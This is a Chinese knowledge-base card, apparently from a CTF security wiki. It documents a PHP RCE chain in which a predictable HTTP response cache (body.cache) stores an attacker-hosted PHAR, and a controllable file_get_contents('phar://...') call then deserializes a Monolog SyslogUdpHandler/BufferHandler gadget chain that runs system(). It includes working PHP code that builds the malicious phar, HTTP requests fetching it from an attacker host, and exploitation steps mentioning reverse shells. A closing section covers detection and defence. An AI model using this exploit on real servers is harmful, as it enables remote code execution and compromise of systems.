---
id: web-php-deserialization-http-cache-phar-file-get-contents-monolog-rce
title: HTTP 响应缓存落盘 PHAR + 可控 file_get_contents(phar://) 反序列化：GET 缓存 body.cache 充当任意文件写，Monolog SyslogUdpHandler/BufferHandler POP 链 RCE
type: scenario
domain: web
path: web/php/deserialization
technique: http-response-cache-phar-monolog-rce
tags:
- web
- php
- deserialization
- phar
- monolog
- object-injection
- rce
- cache
- ctf
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1409
  verified_at: '2026-12-20T06:18:54+08:00'
  notes: 已对照原文核对 GET 响应缓存 body.cache 落盘 phar、data[test]=@phar:// 触发反序列化与 Monolog SyslogUdpHandler/BufferHandler 链；PHP 8.0 起不再自动反序列化 metadata 为补充边界；未实测
url: /docs/web/php/deserialization/web-php-deserialization-http-cache-phar-file-get-contents-monolog-rce/
draft: false
kb_aliases:
- 缓存写 phar 反序列化
- body.cache 当 phar 载荷
- GET 缓存充当任意文件写
- Monolog SyslogUdpHandler 反序列化 RCE
- phar:// 触发 PHP 对象注入
---

## 一句话结论

当应用把外部 URL 的 GET 响应体原样缓存到本地可预测路径（如 `mycache/<REMOTE_ADDR>/md5(url)/body.cache`）时，这段用户可控内容就等价于“任意文件写”：先让应用 GET 攻击者托管的 PHAR 文件写入缓存，再把某处可控的 `file_get_contents` 参数设为 `phar://…/body.cache`，PHP 打开 phar 流时自动反序列化 metadata，触发 Monolog `SyslogUdpHandler`/`BufferHandler` POP 链执行 `system()`，实现无上传点的 RCE。

## 原理

- **缓存即任意文件写**：`cache_set()` 把 GET 响应的 `$response->body` 用 `file_put_contents($cache_dir . "body.cache", $response->body)` 写入 `CACHE/mycache/<REMOTE_ADDR>/<md5(url)>/`；目录与文件名完全可预测（md5 公开 URL）。攻击者让 URL 返回完整 PHAR 字节流，落到磁盘的 `body.cache` 就是合法 phar。
- **phar 元数据自动反序列化**：PHP 的 `phar://` 流包装器在 `file_get_contents`/`finfo`/`filesize` 等打开 phar 时会读取其 metadata 并 `unserialize()`（PHP < 8.0 默认行为；PHP 8.0 起流打开不再自动反序列化 metadata）。因此只要存在“参数可控的文件操作函数”即可触发 PHP 对象注入。
- **可控的 file_get_contents 参数**：同应用 `Cake\Http\Client\FormData::addFile()` 会把 `data[x]=@<path>` 的 `<path>` 直接交给 `file_get_contents()`（见关联卡），所以 POST `data[test]=@phar:///…/body.cache` 就是触发点；同一个 `addFile` 里的 `finfo->file($value)` 也是 phar 触发面。
- **Monolog POP 链（phpggc Monolog/RCE1）**：把 `Monolog\Handler\SyslogUdpHandler` 包住 `Monolog\Handler\BufferHandler`，后者 `$processors = ['current', 'system']`、`$buffer = [$cmd, 'level' => null]`、`$handler = clone $this` 等属性构造好后序列化进 phar 的 metadata；反序列化后对象析构/处理链最终以 `['current','system']` 调用 `system($cmd)`。
- **为什么无上传点也能用**：phar 只要求“有合法 phar 字节落到本地可读路径”，缓存/日志/临时文件等任意写原语都能充当投放点；本例缓存由应用自身的抓取功能提供，无需任何文件上传接口。
- **边界**：PHP ≥ 8.0 无自动 metadata 反序列化；缓存路径不可预测或内容被转义/加前缀（注意 `cache_get` 读回时才加 `<!-- from cache -->` 前缀，落盘文件是原始 body）；Monolog 类不在 classpath 或版本不匹配；文件操作参数不可控时无触发点。

## 触发条件

- 应用把用户可控 URL 的 GET 响应体原样写入本地可预测路径（缓存/临时文件等 = 任意文件写原语）。
- 存在可被用户控制的 `file_get_contents`（或 `finfo`、`getimagesize` 等打开 phar 流的函数）参数。
- 目标 PHP < 8.0（或代码显式调用 `Phar::getMetadata()`），phar 打开即自动反序列化 metadata。
- classpath 中存在可用 POP 链（本例 Monolog `SyslogUdpHandler` + `BufferHandler`，phpggc Monolog/RCE1）。
- 攻击者能构建含 metadata 的合法 PHAR 并托管到可被应用 GET 拉取的地址。

## 利用步骤

1. 审计应用：确认 GET 响应体被写入本地文件且路径可预测（本例 `mycache/<client_ip>/md5(url)/body.cache`）；确认存在可控的 `file_get_contents` 参数（本例 `data[test]=@<path>`）。
2. 用 phpggc Monolog/RCE1 或手写 PHP 生成 `exploit.phar`（metadata 为 `SyslogUdpHandler(BufferHandler(['current','system'], [$cmd, 'level'=>null]))`），托管到攻击者 HTTP 服务器。
3. 发起 `GET /?url=http://attacker/exploit.phar`，应用拉取 phar 并写入 `…/mycache/<client_ip>/<md5(http://attacker/exploit.phar)>/body.cache`。
4. 发起 `POST /?url=http://attacker/&data[test]=@phar://…/body.cache`，`addFile` 对 phar 路径执行 `file_get_contents` → metadata 反序列化 → Monolog 链执行 `system($cmd)`。
5. 通过回连/DNSLog 或写文件验证 RCE；随后执行读取 flag 的命令（若目标 flag 由要求 tty 的 setuid 程序保护，可先用反弹 shell 获得 tty 再执行）。

## PoC

```php
<?php
// phpggc Monolog/RCE1 等价手写：生成 metadata 为 Monolog 链的 phar
namespace Monolog\Handler {
    class SyslogUdpHandler {
        protected $socket;
        function __construct($x) { $this->socket = $x; }
    }
    class BufferHandler {
        protected $handler;
        protected $bufferSize = -1;
        protected $buffer;
        protected $level = null;
        protected $initialized = true;
        protected $bufferLimit = -1;
        protected $processors;
        function __construct($methods, $command) {
            $this->processors = $methods;          // ['current', 'system']
            $this->buffer = [$command];            // ['level' => null] 作第一条记录
            $this->handler = clone $this;
        }
    }
}
namespace {
    $cmd = "id";
    $obj = new \Monolog\Handler\SyslogUdpHandler(
        new \Monolog\Handler\BufferHandler(['current', 'system'], [$cmd, 'level' => null])
    );
    $phar = new Phar('exploit.phar');
    $phar->startBuffering();
    $phar->addFromString('test', 'test');
    $phar->setStub('<?php __HALT_COMPILER(); ?>');
    $phar->setMetadata($obj);
    $phar->stopBuffering();
}
```

```http
# 1) 让应用 GET 攻击者的 phar：响应体落到 body.cache，相当于写任意文件
GET /?url=http://attacker/exploit.phar HTTP/1.1

# 2) 以可控 file_get_contents 参数打开 phar:// 缓存文件，触发反序列化
POST /?url=http://attacker/&data[test]=@phar:///var/www/html/tmp/cache/mycache/<client_ip>/<md5(http://attacker/exploit.phar)>/body.cache HTTP/1.1
```

说明：phar metadata 自动反序列化要求 PHP < 8.0；实际缓存前缀按目标 `CACHE` 目录拼接；`client_ip` 为服务端看到的 `REMOTE_ADDR`。

## 变体与关联

- 关联：[[web-php-framework-cakephp-http-client-formdata-at-file-read]]（提供可控 `file_get_contents` 参数的 `@` 上传语义）、[[web-php-deserialization-finfo-file-buffer-mime-content-type-phar-trigger]]（同一 `addFile` 中 `finfo->file()` 也是 phar 触发面）、[[web-php-rce-flarum-custom-css-phar-monolog-rce]]（同为 Monolog gadget 的 phar RCE，但 phar 落盘来自 CSS 写入）、[[web-php-deserialization-stored-db-url-sync-task-phar-trigger]]（存储型 URL → file_get_contents 触发 phar）、[[web-php-deserialization-session-progress-phar-quotedprintable-filter-decode]]（二进制 phar 的其它落盘解法）。
- 变体：缓存位置由 `REMOTE_ADDR` 与 `md5(url)` 决定，可用 DNS 重绑定/列目录/源码确认；gadget 可换 phpggc 其它 Monolog/Laravel/Guzzle 链；若应用回显 `cache_get` 内容（带 `<!-- from cache -->` 前缀）也不影响 phar 文件本身。
- 边界：PHP ≥ 8.0；缓存内容被编码/截断；Monolog 类不在 classpath；`file_get_contents` 参数校验或禁用 `phar://`。

## 检测与防御

- **禁用/隔离 phar**：对用户可控路径禁用 `phar://`（`stream_wrapper_unregister('phar')` 或校验协议白名单）；升级 PHP ≥ 8.0。
- **落盘缓存**：不要把外部抓取响应体直接写到可预测路径；如需缓存，使用不可预测目录并做内容处理/加前缀，避免成为任意文件写。
- **框架侧**：拒绝 `data` 中以 `@` 开头的值（见 CakePHP FormData 卡），避免用户数组直接交 FormData。
- **检测**：请求参数出现 `phar://`（含 URL 编码）、`@phar`；先 GET 某 URL 缓存随后以 `phar://` 指向其缓存路径的序列；`body.cache` 等缓存文件被其他请求路径引用；反序列化报错/`Monolog\Handler` 异常。
